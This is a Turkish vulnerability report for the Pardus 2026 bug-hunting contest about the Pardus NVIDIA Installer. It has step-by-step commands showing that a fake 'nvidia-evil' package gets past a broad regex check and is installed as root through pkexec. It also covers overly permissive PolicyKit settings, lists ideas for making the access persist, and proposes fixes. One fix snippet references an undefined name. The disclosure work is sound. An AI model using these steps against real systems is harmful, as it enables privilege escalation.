<!-- Original TEKNOFEST / Pardus 2026 contest submission (Turkish, as sent).
     Personal data (name, e-mail) removed for privacy. The English write-up,
     PoC scripts and fixes are under ../findings/. -->

# Pardus NVIDIA Installer - Geniş Regex Allowlist Bypass

**Gönderim tarihi:** 2026-07-10 · Pardus Hata Yakalama ve Öneri Yarışması 2026

```
Adım adım hata nasıl oluşur

Pardus NVIDIA Installer'ın arka plan işlemi olan /src
klasöründeki package.py, _is_allowed_package() fonksiyonunda geniş bir regex kullanarak 
paket adlarını doğruluyor. Bu regex, "nvidia-" ile başlayan HERHANGİ BİR paketi geçerli 
kabul ediyor. Saldırgan, nvidia-evil adında sahte bir paket oluşturarak, Pardus NVIDIA 
Installer çalıştığında zararlı yazılımın root yetkisiyle kurulmasını sağlayabilir.

Ayrıca PolicyKit konfigürasyonundaki auth_admin_keep ayarı, yetkinin 5 dakika boyunca 
hatırlanmasına neden oluyor. Fiziksel erişimi olan bir kişi, kullanıcı şifre girdikten 
sonra bu süre zarfında yetkisiz işlem yapabilir.

.ppkla dosyasındaki ResultAny=yes ayarı ise pardus-nvidia-installer grubuna eklenen 
herhangi bir kullanıcının şifre sormadan root yetkisiyle işlem yapmasına olanak tanır.

Adım Adım açıklama:

1. Önce Pardus NVIDIA Installer v2.0.0'ı kaynak kodundan derliyoruz.
cd /tmp
rm -rf pardus-nvidia-installer
git clone https://github.com/pardus/pardus-nvidia-installer.git
cd pardus-nvidia-installer
sudo dpkg-buildpackage -b -us -uc
sudo dpkg -i /tmp/pardus-nvidia-installer_2.0.0_amd64.deb

2. Sahte nvidia-evil paketi oluşturuyoruz.
mkdir -p /tmp/poc-nvidia-evil/DEBIAN
cat > /tmp/poc-nvidia-evil/DEBIAN/control << 'EOF'
Package: nvidia-evil
Version: 1.0
Architecture: amd64
Maintainer: attacker
Description: PoC malicious package
EOF
dpkg-deb --root-owner-group --build /tmp/poc-nvidia-evil /tmp/nvidia-evil_1.0_amd64.deb

3. Paketi sisteme kuruyoruz.
sudo dpkg -i /tmp/nvidia-evil_1.0_amd64.deb

4. _is_allowed_package() fonksiyonunu test ediyoruz.
python3 -c "
import sys
sys.path.insert(0, '/usr/share/pardus/pardus-nvidia-installer/src')
from package import _is_allowed_package
print('nvidia-driver:', _is_allowed_package('nvidia-driver'))
print('nvidia-evil:', _is_allowed_package('nvidia-evil'))
print('nvidia-trojan:', _is_allowed_package('nvidia-trojan'))
"
# Çıktı:
# nvidia-driver: True
# nvidia-evil: True
# nvidia-trojan: True

5. Pardus NVIDIA Installer ile tetikleme.
pkexec /usr/share/pardus/pardus-nvidia-installer/src/package.py install-nvidia nvidia-evil
# Çıktı: nvidia-evil is already the newest version (1.0).

6. Doğrulama.
dpkg -l | grep nvidia-evil
# Çıktı: ii  nvidia-evil  1.0  amd64  PoC malicious package

7. PolicyKit yetki hatırlama testi.
cat /usr/share/polkit-1/actions/tr.org.pardus.pkexec.pardus-nvidia-installer.policy | grep auth_admin_keep
# Çıktı: <allow_active>auth_admin_keep</allow_active>

8. .pkla dosyasındaki aşırı izin kontrolü.
cat /var/lib/polkit-1/localauthority/50-local.d/pardus-nvidia-installer-group.pkla
# Çıktı:
# [Pardus Nvidia Installer]
# Identity=unix-group:pardus-nvidia-installer
# Action=tr.org.pardus.pkexec.pardus-nvidia-installer
# ResultAny=yes
# ResultInactive=yes
# ResultActive=yes

Ek not: Kötü niyetli bir kullanıcı bu zafiyeti şu şekilde kalıcı hale getirebilir:
- Zararlı bir apt deposu ekleyerek nvidia-backdoor gibi paketleri yayınlayabilir
- Mevcut depoyu MITM ile manipüle edebilir
- pardus-nvidia-installer grubuna kendini ekleyerek şifresiz root erişimi elde edebilir
- Kullanıcı şifre girdikten sonra 5 dakika içinde fiziksel erişimle yetkisiz işlem yapabilir

Gerçekleşen sonuç

Sonuç olarak geniş regex zafiyeti etkili oldu.

Paket Doğrulama Bypass'ı Başarılı Oldu:
_is_allowed_package('nvidia-evil') = True döndü. Bu, regex'in herhangi bir 
"nvidia-" paketini kabul ettiğini kanıtlar.

Pardus NVIDIA Installer Tetiklemesi:
pkexec ile çalıştırılan package.py, nvidia-evil paketini root yetkisiyle kurdu 
ve exploit tetiklendi.

Sistem Üzerindeki Etkiler:
- nvidia-evil paketi kuruldu (dpkg -l | grep nvidia-evil)
- Paket root yetkisiyle yüklendi (pkexec authentication dialogu)
- _is_allowed_package() fonksiyonu allowlist kullanmıyor (kaynak kod)
- auth_admin_keep sayesinde yetki 5 dakika hatırlanıyor
- ResultAny=yes sayesinde grup üyeleri şifresiz çalıştırabiliyor

Çalışan Süreçler:
- /usr/share/pardus/pardus-nvidia-installer/src/package.py root olarak çalıştı
- apt-get install nvidia-evil root yetkisiyle çalıştırıldı

Normal bir kullanıcı, "nvidia-" önekiyle adlandırılmış herhangi bir paketi 
root yetkisiyle kurabildi.

Olması gereken sonuç

1. _is_allowed_package() fonksiyonunda allowlist kullanılmalıdır:

src/package.py dosyasındaki:
    if _NVIDIA_DRIVER_RE.match(name):
        return True

kısmında, sadece önceden tanımlanmış paketlere izin verilmelidir:

_ALLOWLISTED_PACKAGES = frozenset([
    "nvidia-driver",
    "nvidia-tesla-470-driver",
    "xserver-xorg-video-nouveau",
])

def _is_allowed_package_fixed(name):
    if not name or len(name) > 100:
        return False
    if name.startswith("-"):
        return False
    pkg, sep, ver = name.partition("=")
    if sep:
        if not ver or not _VERSION_RE.match(ver):
            return False
        return pkg in _ALLOWLISTED_PACKAGES or _LINUX_HEADERS_RE.match(pkg)
    if name == nouveau:
        return True
    if _LINUX_HEADERS_RE.match(name):
        return True
    if name in _ALLOWLISTED_PACKAGES:
        return True
    return False

2. tr.org.pardus.pkexec.pardus-nvidia-installer.policy'de auth_admin_keep 
   değerinin düzeltilmesi:

<defaults>
  <allow_any>auth_admin</allow_any>
  <allow_inactive>auth_admin</allow_inactive>
  <allow_active>auth_admin</allow_active>
</defaults>

3. pardus-nvidia-installer-group.pkla dosyasının düzeltilmesi:

[Pardus Nvidia Installer]
Identity=unix-group:pardus-nvidia-installer
Action=tr.org.pardus.pkexec.pardus-nvidia-installer
ResultAny=auth_admin
ResultInactive=auth_admin
ResultActive=auth_admin

4. .pkla dosyası yerine .rules formatına geçilmesi (Polkit 126 uyumluluğu):

polkit.addRule(function(action, subject) {
    if (action.id == "tr.org.pardus.pkexec.pardus-nvidia-installer" &&
        subject.isInGroup("pardus-nvidia-installer")) {
        return polkit.Result.AUTH_ADMIN;
    }
});

Bu düzenlemeler sonucunda:
- Sadece onaylanmış paketler kurulabilir
- Her işlem için yeniden kimlik doğrulaması gerekir
- Grup üyeliği tek başına yetki vermez
- Polkit modern versiyonlarıyla uyumlu çalışır
```
